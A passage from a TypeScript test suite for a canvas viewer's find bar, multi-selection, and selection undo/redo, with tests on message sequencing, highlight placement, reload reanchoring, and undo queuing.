    h.receive({ type: "find", document: asked.document, seq: asked.seq, matches, ...over });
  };

  it("asks the last laid-out document on its own seq channel, apart from the selection's", () => {
    const h = harness();
    try {
      h.controller.find("Pay", SAFE);
      h.controller.find("Pay now", SAFE);
      expect(finds(h)).toEqual([{ type: "find", document: "doc", seq: 1, query: "Pay" }, { type: "find", document: "doc", seq: 2, query: "Pay now" }]);
      // The selection channel still starts at 1: find did not raise its seq.
      h.controller.selectElement({ selector: "#cta", doanId: "cta" });
      expect(posted(h).at(-1)).toEqual({ type: "select-anchor", selector: "#cta", doanId: "cta", seq: 1 });
    } finally { h.controller.dispose(); }
  });

  it("asks nothing for an empty or blank query, and clears the matches", () => {
    const h = harness();
    try {
      h.controller.find("pay", SAFE);
      answer(h, [match(20)]);
      h.controller.find("   ", SAFE);
      expect(finds(h)).toHaveLength(1);
      expect(h.controller.findView()).toEqual({ query: null, matches: [], current: -1 });
    } finally { h.controller.dispose(); }
  });

  it("only the answer to the latest request, from the document it went to, counts", () => {
    const h = harness();
    try {
      const listener = vi.fn();
      h.controller.onFind(listener);
      h.controller.find("a", SAFE);
      h.controller.find("ab", SAFE);
      h.receive({ type: "find", document: "doc", seq: 1, matches: [match(20)] });
      h.receive({ type: "find", document: "other", seq: 2, matches: [match(20)] });
      expect(listener).not.toHaveBeenCalled();
      expect(h.controller.findView().matches).toEqual([]);
      h.receive({ type: "find", document: "doc", seq: 2, matches: [match(20), match(40)] });
      expect(listener).toHaveBeenCalledTimes(1);
      expect(h.controller.findView()).toMatchObject({ query: "ab", current: 0 });
      expect(h.controller.findView().matches).toHaveLength(2);
      expect(h.state()?.selection ?? null).toBeNull();
    } finally { h.controller.dispose(); }
  });

  it("a new document at the same href starts the find seq again, re-finds there and drops the old document's answer", () => {
    const h = harness();
    try {
      h.controller.find("pay", SAFE);
      answer(h, [match(20)]);
      h.controller.find("pay", SAFE);
      h.layout({ document: "doc2" });
      expect(finds(h).at(-1)).toEqual({ type: "find", document: "doc2", seq: 1, query: "pay" });
      h.receive({ type: "find", document: "doc", seq: 2, matches: [] });
      expect(h.controller.findView().matches).toHaveLength(1);
      h.receive({ type: "find", document: "doc2", seq: 1, matches: [] });
      expect(h.controller.findView().matches).toEqual([]);
    } finally { h.controller.dispose(); }
  });

  it("a find asked while the canvas loads goes to its first layout", () => {
    const h = selectionHarness();
    try {
      h.controller.command("reload");
      h.controller.find("pay", SAFE);
      expect(finds(h)).toEqual([]);
      h.layout({ document: "doc3" });
      expect(finds(h)).toEqual([{ type: "find", document: "doc3", seq: 1, query: "pay" }]);
    } finally { h.controller.dispose(); }
  });

  it("the canvas's own layout changes re-find 300 ms after the last, keeping the place and the view", () => {
    vi.useFakeTimers();
    const h = harness();
    try {
      h.controller.find("pay", SAFE);
      answer(h, [match(20), match(40), match(60)]);
      h.controller.findStep(1, SAFE);
      h.controller.findStep(1, SAFE);
      const view = h.controller.currentView();
      h.layout({ document: "doc" });
      vi.advanceTimersByTime(200);
      h.layout({ document: "doc" });
      vi.advanceTimersByTime(299);
      expect(finds(h)).toHaveLength(1);
      vi.advanceTimersByTime(1);
      expect(finds(h)).toHaveLength(2);
      // Fewer matches now: the place moves to the last, and a far one does not move the view.
      answer(h, [match(5000), match(6000)]);
      expect(h.controller.findView().current).toBe(1);
      expect(h.controller.currentView()).toEqual(view);
    } finally { h.controller.dispose(); }
  });

  it("the first answer to a query makes its first match current and brings it into the safe area, keeping the zoom", () => {
    const h = harness();
    try {
      const before = h.controller.currentView();
      h.controller.find("pay", SAFE);
      answer(h, [match(3000), match(20)]);
      expect(h.controller.findView().current).toBe(0);
      const view = h.controller.currentView();
      expect(view.scale).toBe(before.scale);
      const shown = boardToScreen(view, { x: 30, y: 3006 });
      expect(shown).toEqual({ x: SAFE.x + SAFE.width / 2, y: SAFE.y + SAFE.height / 2 });
    } finally { h.controller.dispose(); }
  });

  it("next and previous wrap around, and move the view only for a match not already inside the safe area", () => {
    const h = harness();
    try {
      h.controller.find("pay", SAFE);
      answer(h, [match(20), match(40), match(3000)]);
      const start = h.controller.currentView();
      h.controller.findStep(1, SAFE);
      expect(h.controller.findView().current).toBe(1);
      expect(h.controller.currentView()).toEqual(start);
      h.controller.findStep(1, SAFE);
      expect(h.controller.findView().current).toBe(2);
      expect(h.controller.currentView()).not.toEqual(start);
      h.controller.findStep(1, SAFE);
      expect(h.controller.findView().current).toBe(0);
      h.controller.findStep(-1, SAFE);
      expect(h.controller.findView().current).toBe(2);
    } finally { h.controller.dispose(); }
  });

  it("next does nothing without matches", () => {
    const h = harness();
    try {
      h.controller.find("zzz", SAFE);
      answer(h, []);
      const view = h.controller.currentView();
      h.controller.findStep(1, SAFE);
      expect(h.controller.findView()).toMatchObject({ current: -1 });
      expect(h.controller.currentView()).toEqual(view);
    } finally { h.controller.dispose(); }
  });

  it("⌘Return selects the current match's anchor, and only its anchor, even from a forged answer", () => {
    const h = harness();
    try {
      h.controller.find("pay", SAFE);
      answer(h, [match(20, { anchor: { selector: "#forged", doanId: "forged", controlDocument: "doc", controlExpires: 9e15 }, extra: true })]);
      expect(h.controller.selectFindMatch()).toBe(true);
      expect(posted(h).at(-1)).toEqual({ type: "select-anchor", selector: "#forged", doanId: "forged", seq: 1 });
    } finally { h.controller.dispose(); }
  });

  it("⌘Return does nothing with the Hand tool, for a match outside every frame, or without a match", () => {
    const h = harness();
    try {
      expect(h.controller.selectFindMatch()).toBe(false);
      h.controller.find("pay", SAFE);
      answer(h, [match(20, { frame: null }), match(40)]);
      expect(h.controller.selectFindMatch()).toBe(false);
      h.controller.findStep(1, SAFE);
      h.controller.setTool("hand");
      expect(h.controller.selectFindMatch()).toBe(false);
      expect(posted(h).some(message => message.type === "select-anchor")).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("clearing forgets the query and the matches, drops a late answer and stops re-finding", () => {
    vi.useFakeTimers();
    const h = harness();
    try {
      h.controller.find("pay", SAFE);
      h.controller.clearFind();
      answer(h, [match(20)]);
      expect(h.controller.findView()).toEqual({ query: null, matches: [], current: -1 });
      h.layout({ document: "doc" });
      h.layout({ document: "doc2" });
      vi.advanceTimersByTime(1000);
      expect(finds(h)).toHaveLength(1);
    } finally { h.controller.dispose(); }
  });

  it("a layout for another document in the same canvas (a link) ends the find and tells the listener once", () => {
    const h = harness();
    try {
      const listener = vi.fn();
      h.controller.onFind(listener);
      h.controller.find("pay", SAFE);
      answer(h, [match(20)]);
      listener.mockClear();
      h.layout({ href: h.other.url, document: "linked" });
      expect(listener.mock.calls).toEqual([[{ query: null, matches: [], current: -1 }]]);
    } finally { h.controller.dispose(); }
  });

  it("opening another canvas ends the find", () => {
    const h = harness();
    try {
      h.controller.find("pay", SAFE);
      answer(h, [match(20)]);
      h.controller.openCanvas("/repo", h.other);
      expect(h.controller.findView()).toEqual({ query: null, matches: [], current: -1 });
    } finally { h.controller.dispose(); }
  });

  describe("highlights", () => {
    // Shown highlights in drawing order: screen px boxes, the current match marked.
    const hits = (h: H) => h.marks.filter(mark => mark.className.split(" ").includes("find-hit") && !mark.hidden && mark.isConnected)
      .map(mark => ({ current: mark.className.split(" ").includes("current"), left: mark.style.left, top: mark.style.top, width: mark.style.width, height: mark.style.height }));
    const box = (h: H, rect: { x: number; y: number; width: number; height: number }) => {
      const view = h.controller.currentView();
      return { left: `${view.x + rect.x * view.scale}px`, top: `${view.y + rect.y * view.scale}px`, width: `${rect.width * view.scale}px`, height: `${rect.height * view.scale}px` };
    };

    it("draws every match on screen at screen px outside the board transform, the current one marked and last", () => {
      const h = harness();
      try {
        h.controller.find("pay", SAFE);
        answer(h, [match(20), match(40, { rects: [{ x: 10, y: 40, width: 40, height: 12 }, { x: 10, y: 54, width: 20, height: 12 }] })]);
        expect(hits(h)).toEqual([
          { current: false, ...box(h, { x: 10, y: 40, width: 40, height: 12 }) },
          { current: false, ...box(h, { x: 10, y: 54, width: 20, height: 12 }) },
          { current: true, ...box(h, { x: 10, y: 20, width: 40, height: 12 }) },
        ]);
        h.controller.findStep(1, SAFE);
        expect(hits(h).filter(hit => hit.current)).toEqual([
          { current: true, ...box(h, { x: 10, y: 40, width: 40, height: 12 }) },
          { current: true, ...box(h, { x: 10, y: 54, width: 20, height: 12 }) },
        ]);
      } finally { h.controller.dispose(); }
    });

    it("follows a pan, keeps at least 6 px around the match's centre, and leaves out boxes off the area", () => {
      const h = harness();
      try {
        h.controller.find("pay", SAFE);
        answer(h, [match(20, { rects: [{ x: 10, y: 20, width: 2, height: 1 }] }), match(20000)]);
        const view = h.controller.currentView();
        const centre = { x: view.x + 11 * view.scale, y: view.y + 20.5 * view.scale };
        expect(hits(h)).toEqual([{ current: true, left: `${centre.x - 3}px`, top: `${centre.y - 3}px`, width: "6px", height: "6px" }]);
        h.controller.wheel({ dx: 10, dy: 20, ctrl: false, meta: false, deltaMode: 0 }, { x: 200, y: 100 });
        expect(hits(h)).toEqual([{ current: true, left: `${centre.x - 13}px`, top: `${centre.y - 23}px`, width: "6px", height: "6px" }]);
      } finally { h.controller.dispose(); }
    });

    it("clearing the find, or an answer with no match, takes every highlight away", () => {
      const h = harness();
      try {
        h.controller.find("pay", SAFE);
        answer(h, [match(20), match(40)]);
        expect(hits(h)).toHaveLength(2);
        h.controller.clearFind();
        expect(hits(h)).toEqual([]);
        h.controller.find("zzz", SAFE);
        answer(h, [match(20)]);
        h.controller.find("zzzz", SAFE);
        answer(h, []);
        expect(hits(h)).toEqual([]);
      } finally { h.controller.dispose(); }
    });
  });

  describe("following", () => {
    const FRAMES = [{ id: "intro", x: 0, y: 0, width: 10, height: 10 }, { id: "hero", x: 0, y: 20, width: 10, height: 10 }, { id: "far", x: 0, y: 2000, width: 100, height: 100 }, { id: "farther", x: 0, y: 4000, width: 100, height: 100 }];
    const setWork = (h: H, frame: string) =>
      h.controller.setWork({ root: "/repo", path: h.row.path, work: { source: "terminal:claude:s1", key: "terminal:t1", frame, waiting: false }, keys: ["terminal:t1"] });

    it("moving to a match is the person's activity, so following does not take the view", () => {
      vi.useFakeTimers();
      vi.setSystemTime(0);
      const h = selectionHarness();
      try {
        h.layout({ document: "doc", frames: FRAMES });
        vi.advanceTimersByTime(5000);
        h.controller.setWork({ root: "/repo", path: h.row.path, work: null, keys: [] });
        setWork(h, "intro");
        h.controller.find("pay", SAFE);
        answer(h, [match(20), match(40)]);
        h.controller.findStep(1, SAFE);
        const before = h.controller.currentView();
        vi.advanceTimersByTime(5000);
        setWork(h, "far");
        expect(h.controller.currentView()).toEqual(before);
      } finally { h.controller.dispose(); }
    });

    it("does not take the view while focus is in the find bar, rested or not, and follows once it leaves", () => {
      vi.useFakeTimers();
      vi.setSystemTime(0);
      const h = selectionHarness();
      try {
        h.layout({ document: "doc", frames: FRAMES });
        h.controller.setWork({ root: "/repo", path: h.row.path, work: null, keys: [] });
        setWork(h, "intro");
        h.doc.activeElement = { closest: (selector: string) => selector === ".doan-find" ? {} : null };
        vi.advanceTimersByTime(5000);
        const before = h.controller.currentView();
        setWork(h, "far");
        vi.advanceTimersByTime(10000);
        expect(h.controller.currentView()).toEqual(before);
        h.doc.activeElement = null;
        vi.advanceTimersByTime(10000);
        setWork(h, "farther");
        expect(h.controller.currentView()).not.toEqual(before);
      } finally { h.controller.dispose(); }
    });
  });
});

describe("multi-select", () => {
  afterEach(() => { vi.useRealTimers(); vi.unstubAllGlobals(); });
  const targetA = {
    rect: { x: 40, y: 60, width: 200, height: 280 },
    tag: "section",
    frame: { id: "sign-in", title: "Sign in" },
    frameIndex: 0,
    path: [{ label: "sign-in", selector: '[data-doan-frame="sign-in"]' }],
  };
  const targetB = {
    rect: { x: 620, y: 60, width: 200, height: 280 },
    tag: "section",
    frame: { id: "sign-up", title: "Sign up" },
    frameIndex: 1,
    path: [{ label: "sign-up", selector: '[data-doan-frame="sign-up"]' }],
  };

  it("draws per-item outlines plus union box outline and one multi bubble with count and accessible name", () => {
    const h = selectionHarness();
    try {
      h.receive({ type: "select", seq: 1, targets: [targetA, targetB] });
      expect(h.state().selections).toHaveLength(2);
      expect(h.state().selection?.frame?.id).toBe("sign-up");
      expect(h.send).toHaveBeenLastCalledWith([
        { root: "/repo", canvas: { path: ".doan/canvases/a.html", id: "a" }, frame: { id: "sign-in", title: "Sign in" } },
        { root: "/repo", canvas: { path: ".doan/canvases/a.html", id: "a" }, frame: { id: "sign-up", title: "Sign up" } },
      ]);
      const union = h.markOf("selected")!;
      expect(union.hidden).toBe(false);
      const dims = h.markOf("dims")!;
      expect(dims.children.find(child => child.className === "")?.textContent).toBe("2 selected · 780 × 280");
      expect(dims.getAttribute?.("role")).toBe("group");
      expect(dims.getAttribute?.("aria-label")).toBe("2 selected");
      // Two individual outlines + one union box outline.
      const selectedMarks = h.marks.filter(node => node.className.startsWith("mark selected") && !node.hidden);
      expect(selectedMarks).toHaveLength(3);
    } finally { h.controller.dispose(); }
  });

  it("shows the 33rd cap toast without clearing the current selection", () => {
    const h = selectionHarness();
    const toasts: string[] = [];
    h.controller.onToast = text => toasts.push(text);
    try {
      h.receive({ type: "select", seq: 1, targets: [targetA, targetB] });
      h.receive({ type: "select", seq: 2, targets: [], refused: "cap" });
      expect(h.state().selections).toHaveLength(2);
      expect(toasts).toEqual(["You can select up to 32 at once. Shift-click a selected one to remove it."]);
    } finally { h.controller.dispose(); }
  });

  it("reanchors with anchors array on reload and shows partial or full loss toasts", () => {
    const h = selectionHarness();
    try {
      h.layout({ document: "doc1" });
      h.receive({ type: "select", seq: 1, targets: [targetA, targetB] });
      h.layout({ document: "doc2" });
      const posted = h.current().contentWindow.postMessage.mock.calls.map(c => c[0] as Record<string, unknown>);
      expect(posted.find(m => m.type === "select-anchor")).toEqual({
        type: "select-anchor",
        seq: 1,
        anchors: [
          { frame: "sign-in", selector: '[data-doan-frame="sign-in"]' },
          { frame: "sign-up", selector: '[data-doan-frame="sign-up"]' },
        ],
      });
      // Partial loss: only targetA survived
      h.receive({ type: "select", seq: 1, answer: "select-anchor", targets: [targetA] });
      expect(h.state().selections).toHaveLength(1);
      expect(h.state().notice).toBe("1 of 2 selected is no longer in the canvas.");
      // Full loss on next reload
      h.layout({ document: "doc3" });
      h.receive({ type: "select", seq: 1, answer: "select-anchor", targets: [] });
      expect(h.state().selections).toEqual([]);
      expect(h.state().notice).toBe("The selection is no longer in the canvas.");
    } finally { h.controller.dispose(); }
  });

  it("Esc clears multi-selection at once and moves focus to the board area when cleared from a bubble button", () => {
    const h = selectionHarness();
    const button = { focus: vi.fn(), isConnected: true };
    h.controller.bubbleAdd = { host: vi.fn(), onAdd: vi.fn(), button: () => button as unknown as HTMLElement, onFocusLost: vi.fn() };
    h.viewport.focus.mockImplementation(() => { h.doc.activeElement = h.viewport; });
    try {
      h.receive({ type: "select", seq: 1, targets: [targetA, targetB] });
      h.doc.activeElement = button;
      h.viewport.focus.mockClear();
      h.key("Escape");
      expect(h.state().selections).toEqual([]);
      expect(h.send).toHaveBeenLastCalledWith([]);
      expect(h.viewport.focus).toHaveBeenCalledWith({ preventScroll: true });
      expect(h.controller.bubbleAdd.onFocusLost).not.toHaveBeenCalled();
    } finally { h.controller.dispose(); }
  });

  it("sends hover-shift on Shift keydown/keyup and updates shiftHeld from pointer events", () => {
    const h = selectionHarness();
    try {
      h.layout({ document: "doc1" });
      h.key("Shift");
      h.host.dispatchEvent(Object.assign(new Event("keyup"), { key: "Shift" }));
      const posted = h.current().contentWindow.postMessage.mock.calls.map(c => c[0] as Record<string, unknown>);
      expect(posted.filter(m => m.type === "hover-shift")).toEqual([
        { type: "hover-shift", shift: true, seq: 1 },
        { type: "hover-shift", shift: false, seq: 2 },
      ]);
      // Shift held then released inside iframe -> pointermove with shiftKey:false clears shiftHeld so reload won't resend it
      h.key("Shift");
      h.host.dispatchEvent(Object.assign(new Event("pointermove"), { buttons: 0, altKey: false, metaKey: false, shiftKey: false }));
      const before = h.current().contentWindow.postMessage.mock.calls.length;
      h.layout({ document: "doc2" });
      const after = h.current().contentWindow.postMessage.mock.calls.slice(before).map(c => c[0] as Record<string, unknown>);
      expect(after.filter(m => m.type === "hover-shift")).toEqual([]);
    } finally { h.controller.dispose(); }
  });

  it("exposes selections in controlFacts and clears multi-selection on controlSelection parent", async () => {
    const h = selectionHarness();
    try {
      h.layout({ document: "doc-1" });
      h.receive({ type: "select", seq: 1, targets: [targetA, targetB] });
      const facts = h.controller.controlFacts();
      expect(facts.selections).toHaveLength(2);
      expect(facts.selections[0]?.frame?.id).toBe("sign-in");
      expect(facts.selections[1]?.frame?.id).toBe("sign-up");
      const res = await h.controller.controlSelection({ root: "/repo", path: h.row.path, document: "doc-1" }, { kind: "parent" });
      expect(res.outcome).toBe("cleared");
      expect(h.state().selections).toEqual([]);
    } finally { h.controller.dispose(); }
  });

  describe("a select that tells which selected nodes the canvas kept", () => {
    const flush = async () => { for (let i = 0; i < 4; i++) await Promise.resolve(); };

    it("is not the person's click: no person activity and no focus check", async () => {
      vi.useFakeTimers();
      const h = selectionHarness();
      try {
        vi.setSystemTime(1_000_000);
        h.receive({ type: "select", seq: 1, targets: [targetA, targetB] });
        await flush();
        h.pointer.mockClear();
        h.viewport.focus.mockClear();
        const clickedAt = h.controller.personMovedAt();
        vi.setSystemTime(1_010_000);
        h.receive({ type: "select", seq: 1, answer: "kept", targets: [targetA] });
        await flush();
        expect(h.state().selections).toHaveLength(1);
        expect(h.controller.personMovedAt()).toBe(clickedAt);
        expect(h.pointer).not.toHaveBeenCalled();
        expect(h.viewport.focus).not.toHaveBeenCalled();
      } finally { h.controller.dispose(); }
    });

    it("does not end a pending app-control selection as superseded", async () => {
      const h = selectionHarness();
      try {
        h.layout({ document: "doc-1" });
        h.receive({ type: "select", seq: 1, targets: [targetA, targetB] });
        const result = h.controller.controlSelection({ root: "/repo", path: h.row.path, document: "doc-1" }, { kind: "select", anchor: { selector: "#late" } });
        const command = h.current().contentWindow.postMessage.mock.calls.map(call => call[0] as Record<string, unknown>).filter(message => message.type === "select-anchor").at(-1)!;
        let settled = false; void result.then(() => { settled = true; });
        h.receive({ type: "select", seq: command.seq, answer: "kept", targets: [targetA] });
        await Promise.resolve();
        expect(settled).toBe(false);
        h.receive({ type: "select", seq: command.seq, answer: "select-anchor", targets: [targetB] });
        await expect(result).resolves.toMatchObject({ outcome: "selected" });
      } finally { h.controller.dispose(); }
    });
  });

  it("applies measuring class only to the union box outline, never to individual selected marks", () => {
    const h = selectionHarness();
    try {
      h.receive({ type: "select", seq: 1, targets: [targetA, targetB] });
      h.receive({ type: "hover", seq: 1, rect: { x: 330, y: 60, width: 200, height: 280 } });
      h.key("Alt");
      const union = h.markOf("selected")!;
      expect(union.className).toBe("mark selected measuring");
      const individual = h.marks.filter(node => node !== union && node.className.startsWith("mark selected") && !node.hidden);
      expect(individual).toHaveLength(2);
      for (const mark of individual) expect(mark.className).toBe("mark selected");
      // When the canvas suppresses hover (Option over a selected node or descendant), measuring stops.
      h.receive({ type: "hover", seq: 2, rect: null });
      expect(union.className).toBe("mark selected");
    } finally { h.controller.dispose(); }
  });

  it("does not show a reload-lost toast when a newer select-anchor (e.g. find ⌘Return or selectElement) answers during a reload reanchor window", () => {
    const h = selectionHarness();
    try {
      h.layout({ document: "doc1" });
      h.receive({ type: "select", seq: 1, targets: [targetA, targetB] });
      // Reload starts reanchor at seq 1.
      h.layout({ document: "doc2" });
      // Before reanchor answers, user triggers selectElement (seq 2).
      h.controller.selectElement({ frame: "sign-in", selector: '[data-doan-frame="sign-in"]' });
      h.receive({ type: "select", seq: 2, answer: "select-anchor", targets: [targetA] });
      expect(h.state().selections).toHaveLength(1);
      expect(h.state().notice).toBe("");
    } finally { h.controller.dispose(); }
  });
});

describe("selection undo and redo", () => {
  const mkTarget = (id: string, frameId = "hero", frameIndex = 1, element = true) => element
    ? {
      rect: { x: 10, y: 20, width: 60, height: 18 }, tag: "div", frame: { id: frameId }, frameIndex,
      element: { doanId: id, selector: `[data-doan-id="${id}"]`, html: `<div>${id}</div>` },
      path: [{ label: id, selector: `[data-doan-id="${id}"]`, doanId: id }],
    }
    : {
      rect: { x: 0, y: 20, width: 100, height: 100 }, tag: "section", frame: { id: frameId }, frameIndex,
      path: [{ label: frameId, selector: `[data-doan-frame="${frameId}"]` }],
    };
  const targetA = mkTarget("a");
  const targetB = mkTarget("b");
  const targetC = mkTarget("c");
  const frameIntro = mkTarget("intro", "intro", 0, false);
  const frameHero = mkTarget("hero", "hero", 1, false);
  const posted = (h: ReturnType<typeof selectionHarness>) => h.current().contentWindow.postMessage.mock.calls.map(c => c[0] as Record<string, unknown>);
  const lastSelectAnchor = (h: ReturnType<typeof selectionHarness>) => posted(h).filter(m => m.type === "select-anchor").at(-1);
  const selectionIds = (h: ReturnType<typeof selectionHarness>) => (h.state().selections as { element?: { doanId?: string } }[]).map(s => s.element?.doanId);

  it("records click, Shift-click add/remove, Esc step, Esc multi-clear, blank click clear, frame pick and selectElement", () => {
    const h = selectionHarness();
    const statuses: string[] = [];
    h.controller.onSelectionStatus = text => statuses.push(text);
    try {
      h.layout({ document: "doc1" });
      // Click A, Shift-click add B, Shift-click remove B (back to A).
      h.receive({ type: "select", seq: 1, targets: [targetA] });
      h.receive({ type: "select", seq: 2, targets: [targetA, targetB] });
      h.receive({ type: "select", seq: 3, targets: [targetA] });
      // Esc step to parent frame hero.
      h.key("Escape");
      const escSeq = posted(h).filter(m => m.type === "select-parent").at(-1)!.seq as number;
      h.receive({ type: "select", seq: escSeq, answer: "select-parent", targets: [frameHero] });
      // Frame drawer pick intro (pickFrameCommand).
      h.controller.selectFrame(0, "intro");
      const pickSeq = posted(h).filter(m => m.type === "pick-frame").at(-1)!.seq as number;
      h.receive({ type: "select", seq: pickSeq, targets: [frameIntro] });
      // Element menu / Find ⌘Return selectElement C.
      h.controller.selectElement({ doanId: "c", selector: '[data-doan-id="c"]' });
      const elemSeq = lastSelectAnchor(h)!.seq as number;
      h.receive({ type: "select", seq: elemSeq, answer: "select-anchor", targets: [targetC] });
      // Blank click clear inside canvas.
      h.receive({ type: "clear", seq: elemSeq + 1 });

      // Walk back through every recorded step.
      h.controller.undoSelection();
      let cmd = lastSelectAnchor(h)!;
      expect(cmd.anchors).toEqual([{ doanId: "c", selector: '[data-doan-id="c"]' }]);
      h.receive({ type: "select", seq: cmd.seq, answer: "select-anchor", targets: [targetC] });
      expect(statuses.at(-1)).toBe("1 selected");

      h.controller.undoSelection();
      cmd = lastSelectAnchor(h)!;
      expect(cmd.anchors).toEqual([{ frame: "intro", selector: '[data-doan-frame="intro"]' }]);
      h.receive({ type: "select", seq: cmd.seq, answer: "select-anchor", targets: [frameIntro] });

      h.controller.undoSelection();
      cmd = lastSelectAnchor(h)!;
      expect(cmd.anchors).toEqual([{ frame: "hero", selector: '[data-doan-frame="hero"]' }]);
      h.receive({ type: "select", seq: cmd.seq, answer: "select-anchor", targets: [frameHero] });

      h.controller.undoSelection();
      cmd = lastSelectAnchor(h)!;
      expect(cmd.anchors).toEqual([{ doanId: "a", selector: '[data-doan-id="a"]' }]);
      h.receive({ type: "select", seq: cmd.seq, answer: "select-anchor", targets: [targetA] });

      h.controller.undoSelection();
      cmd = lastSelectAnchor(h)!;
      expect(cmd.anchors).toEqual([{ doanId: "a", selector: '[data-doan-id="a"]' }, { doanId: "b", selector: '[data-doan-id="b"]' }]);
      h.receive({ type: "select", seq: cmd.seq, answer: "select-anchor", targets: [targetA, targetB] });
      expect(statuses.at(-1)).toBe("2 selected");

      // Multi-selection Esc clear (escapeNow) records empty step and can be undone.
      h.key("Escape");
      expect(h.state().selections).toEqual([]);
      h.controller.undoSelection();
      cmd = lastSelectAnchor(h)!;
      expect(cmd.anchors).toEqual([{ doanId: "a", selector: '[data-doan-id="a"]' }, { doanId: "b", selector: '[data-doan-id="b"]' }]);
      h.receive({ type: "select", seq: cmd.seq, answer: "select-anchor", targets: [targetA, targetB] });
    } finally { h.controller.dispose(); }
  });

  it("does not record controlSelection, reanchor replies, kept, cap refusals, Hand or pick clears", async () => {
    const h = selectionHarness();
    try {
      h.layout({ document: "doc1" });
      h.receive({ type: "select", seq: 1, targets: [targetA] });
      h.receive({ type: "select", seq: 2, targets: [targetB] });

      // App control selects C: unrecorded, so first undo returns to B, second to A.
      const ctrl = h.controller.controlSelection({ root: "/repo", path: h.row.path, document: "doc1" }, { kind: "select", anchor: { doanId: "c", selector: '[data-doan-id="c"]' } });
      const ctrlCmd = lastSelectAnchor(h)!;
      h.receive({ type: "select", seq: ctrlCmd.seq, answer: "select-anchor", targets: [targetC] });
      await ctrl;

      // kept and refused:"cap" do not record.
      h.receive({ type: "select", seq: (ctrlCmd.seq as number) + 1, answer: "kept", targets: [targetC] });
      h.receive({ type: "select", seq: (ctrlCmd.seq as number) + 2, refused: "cap", targets: [targetC] });

      // Reload reanchor reply does not record.
      h.controller.command("reload");
      h.layout({ document: "doc2" });
      const reanchorCmd = lastSelectAnchor(h)!;
      h.receive({ type: "select", seq: reanchorCmd.seq, answer: "select-anchor", targets: [targetC] });

      h.controller.undoSelection();
      let cmd = lastSelectAnchor(h)!;
      expect(cmd.anchors).toEqual([{ doanId: "b", selector: '[data-doan-id="b"]' }]);
      h.receive({ type: "select", seq: cmd.seq, answer: "select-anchor", targets: [targetB] });

      // Switch to Hand (clears selection, unrecorded) then back to Select: undo restores B.
      h.controller.setTool("hand");
      expect(h.state().selections).toEqual([]);
      h.controller.setTool("select");
      h.controller.undoSelection();
      cmd = lastSelectAnchor(h)!;
      expect(cmd.anchors).toEqual([{ doanId: "b", selector: '[data-doan-id="b"]' }]);
      h.receive({ type: "select", seq: cmd.seq, answer: "select-anchor", targets: [targetB] });

      // Start pick (clears selection, unrecorded) then cancel: undo restores B.
      h.controller.pick();
      h.controller.cancelPick();
      h.controller.undoSelection();
      cmd = lastSelectAnchor(h)!;
      expect(cmd.anchors).toEqual([{ doanId: "b", selector: '[data-doan-id="b"]' }]);
      h.receive({ type: "select", seq: cmd.seq, answer: "select-anchor", targets: [targetB] });

      // Next undo steps back to A.
      h.controller.undoSelection();
      cmd = lastSelectAnchor(h)!;
      expect(cmd.anchors).toEqual([{ doanId: "a", selector: '[data-doan-id="a"]' }]);
      h.receive({ type: "select", seq: cmd.seq, answer: "select-anchor", targets: [targetA] });
    } finally { h.controller.dispose(); }
  });

  it("queues a second ⌘Z arriving before the first reply and applies both in order", () => {
    const h = selectionHarness();
    const statuses: string[] = [];
    h.controller.onSelectionStatus = text => statuses.push(text);
    try {
      h.layout({ document: "doc1" });
      h.receive({ type: "select", seq: 1, targets: [targetA] });
      h.receive({ type: "select", seq: 2, targets: [targetB] });
      h.receive({ type: "select", seq: 3, targets: [targetC] });

      h.controller.undoSelection();
      h.controller.undoSelection();
      const sentBeforeReply = posted(h).filter(m => m.type === "select-anchor");
      expect(sentBeforeReply).toHaveLength(1);
      expect(sentBeforeReply[0]!.anchors).toEqual([{ doanId: "b", selector: '[data-doan-id="b"]' }]);

      h.receive({ type: "select", seq: sentBeforeReply[0]!.seq, answer: "select-anchor", targets: [targetB] });
      const sentAfterFirst = posted(h).filter(m => m.type === "select-anchor");
      expect(sentAfterFirst).toHaveLength(2);
      expect(sentAfterFirst[1]!.anchors).toEqual([{ doanId: "a", selector: '[data-doan-id="a"]' }]);

      h.receive({ type: "select", seq: sentAfterFirst[1]!.seq, answer: "select-anchor", targets: [targetA] });
      expect(selectionIds(h)).toEqual(["a"]);
      expect(statuses).toEqual(["1 selected", "1 selected"]);
    } finally { h.controller.dispose(); }
  });

  it("drops pending history command and queue if a person clicks before the reply arrives", () => {
    const h = selectionHarness();
    try {
      h.layout({ document: "doc1" });
      h.receive({ type: "select", seq: 1, targets: [targetA] });
      h.receive({ type: "select", seq: 2, targets: [targetB] });

      h.controller.undoSelection();
      h.controller.undoSelection();
      const pendingCmd = lastSelectAnchor(h)!;
      // Person clicks C at the same seq as pendingCmd (no answer): canvas drops the command, so no select-anchor reply ever arrives.
      h.receive({ type: "select", seq: pendingCmd.seq, targets: [targetC] });
      expect(selectionIds(h)).toEqual(["c"]);
      // Queued second undo never fires.
      expect(posted(h).filter(m => m.type === "select-anchor")).toHaveLength(1);
      // A following ⌘Z is not stuck behind the dropped pendingHistory and undoes C back to B.
      h.controller.undoSelection();
      const nextCmd = lastSelectAnchor(h)!;
      expect(posted(h).filter(m => m.type === "select-anchor")).toHaveLength(2);
      expect(nextCmd.anchors).toEqual([{ doanId: "b", selector: '[data-doan-id="b"]' }]);
      h.receive({ type: "select", seq: nextCmd.seq, answer: "select-anchor", targets: [targetB] });
      expect(selectionIds(h)).toEqual(["b"]);
    } finally { h.controller.dispose(); }
  });

  it("drops pending history command and queue on a same-URL document token change while keeping history", () => {
    const h = selectionHarness();
    try {
      h.layout({ document: "doc1" });
      h.receive({ type: "select", seq: 1, targets: [targetA] });
      h.receive({ type: "select", seq: 2, targets: [targetB] });

      h.controller.undoSelection();
      h.controller.undoSelection();
      // Canvas replaces its own document at the same URL (new document token).
      h.layout({ document: "doc2" });
      const reanchorCmd = lastSelectAnchor(h)!;
      h.receive({ type: "select", seq: reanchorCmd.seq, answer: "select-anchor", targets: [targetB] });
      // History survived: a fresh undo steps back to A.
      h.controller.undoSelection();
      const afterReloadCmd = lastSelectAnchor(h)!;
      expect(afterReloadCmd.anchors).toEqual([{ doanId: "a", selector: '[data-doan-id="a"]' }]);
      h.receive({ type: "select", seq: afterReloadCmd.seq, answer: "select-anchor", targets: [targetA] });
      expect(selectionIds(h)).toEqual(["a"]);
    } finally { h.controller.dispose(); }
  });

  it("skips all-missing steps without a toast and restores the pre-undo selection when no step remains", () => {
    const h = selectionHarness();
    const toasts: string[] = [];
    const statuses: string[] = [];
